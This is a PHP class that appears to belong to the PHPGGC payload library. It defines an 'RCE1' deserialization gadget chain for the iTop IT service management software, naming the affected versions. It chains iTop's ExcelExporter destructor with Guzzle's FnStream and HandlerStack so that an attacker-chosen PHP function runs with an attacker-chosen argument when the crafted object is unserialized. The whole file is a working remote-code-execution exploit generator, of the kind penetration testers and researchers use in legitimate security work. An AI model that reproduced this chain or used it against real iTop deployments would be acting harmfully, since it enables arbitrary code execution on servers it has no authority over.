<?php

namespace GadgetChain\iTop;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '2.7.7 <= 2.7.13, 3.0.2-1 <= 3.3.0-1+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/guzzle 6.x or 7.x, which iTop ships in lib/ since 2.7.7 and 3.0.2-1.
    FnStream::__wakeup() throws, which destroys the ExcelExporter object and runs its destructor.
    The two Guzzle objects, FnStream and HandlerStack::resolve(), are the end of Guzzle/RCE2 and
    Guzzle/RCE3 by mir-hossein.';

    public function generate(array $parameters)
    {
        return new \ExcelExporter(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
